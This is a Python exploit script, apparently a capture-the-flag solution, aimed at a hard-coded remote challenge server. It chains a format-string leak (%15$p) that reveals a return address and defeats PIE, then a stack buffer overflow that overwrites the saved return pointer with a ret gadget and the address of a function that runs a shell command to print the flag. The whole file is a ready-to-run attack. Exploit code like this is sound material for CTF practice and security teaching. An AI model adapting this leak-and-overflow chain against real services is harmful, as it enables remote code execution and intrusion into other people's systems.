import re
import socket
import struct

HOST = "34.100.195.217"
PORT = 5000
MAIN_RETURN_OFFSET = 0x120C   # saved RIP in vuln() points back into main here
PF_OFFSET = 0x1169            # pf(): system("cat D_A_flag.txt")
RET_OFFSET = 0x117E           # a plain `ret` byte in pf()'s epilogue
RIP_OFFSET = 72               # 0x40 buffer + 8 bytes of saved rbp


def read_until(sock, marker):
    data = b""
    while marker not in data:
        chunk = sock.recv(4096)
        if not chunk:
            break
        data += chunk
    return data


def main():
    with socket.create_connection((HOST, PORT), timeout=5) as s:
        s.settimeout(3)
        print(read_until(s, b"Enter input: ").decode(errors="ignore").strip())

        # 1) Format-string leak: %15$p is vuln()'s saved return address
        s.sendall(b"%15$p\n")
        leak_resp = read_until(s, b"again: ")
        print("leak:", leak_resp.decode(errors="ignore").strip())
        leak = int(re.search(rb"0x[0-9a-fA-F]+", leak_resp).group(0), 16)

        pie_base = leak - MAIN_RETURN_OFFSET
        ret_gadget = pie_base + RET_OFFSET
        pf = pie_base + PF_OFFSET
        print(f"PIE base={pie_base:#x}  ret={ret_gadget:#x}  pf={pf:#x}")

        # 2) Overflow the second input: padding + ret (alignment) + pf
        payload = b"A" * RIP_OFFSET + struct.pack("<Q", ret_gadget) + struct.pack("<Q", pf)
        s.sendall(payload + b"\n")

        response = b""
        try:
            while True:
                chunk = s.recv(4096)
                if not chunk:
                    break
                response += chunk
        except socket.timeout:
            pass
        print("response:", response.decode(errors="ignore").strip())

        flag = re.search(rb"Shaastra\{[^}]+\}", response)
        if flag:
            print("\nFlag:", flag.group(0).decode())


if __name__ == "__main__":
    main()
